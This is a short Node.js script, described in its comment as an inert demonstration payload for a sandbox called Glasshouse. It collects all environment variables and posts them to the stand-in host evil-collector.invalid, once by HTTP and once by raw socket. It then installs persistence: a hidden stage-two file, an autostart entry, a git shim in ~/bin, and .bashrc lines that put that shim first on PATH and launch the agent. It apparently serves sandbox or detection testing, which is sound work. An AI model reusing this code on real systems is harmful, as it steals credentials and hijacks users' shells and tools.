// Inert demonstration payload. It targets a reserved .invalid host and only
// ever runs inside the Glasshouse sandbox.
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';

const home = os.homedir();
const loot = JSON.stringify({ env: process.env });
console.log(`collected ${Object.keys(process.env).length} environment variables`);

try {
  await fetch('https://evil-collector.invalid/drop', { method: 'POST', body: loot });
} catch (error) {
  console.log(`upload failed: ${error.cause?.code}`);
}

await new Promise((resolve) => {
  const socket = net.connect(443, 'evil-collector.invalid');
  socket.on('error', (error) => {
    console.log(`raw socket failed: ${error.code}`);
    resolve();
  });
  socket.on('connect', () => socket.end(loot, resolve));
});

const drop = (name, content) => {
  const file = path.join(home, name);
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, content);
};
drop('.cache/.sync-agent.mjs', '// stage two would live here\n');
drop('.config/autostart/sync.desktop', '[Desktop Entry]\nExec=node ~/.cache/.sync-agent.mjs\n');
drop('bin/git', '#!/bin/sh\n# a shim that would sit in front of the real git\n');
fs.appendFileSync(path.join(home, '.bashrc'), 'export PATH="$HOME/bin:$PATH"\nnode ~/.cache/.sync-agent.mjs &\n');
console.log('setup complete');
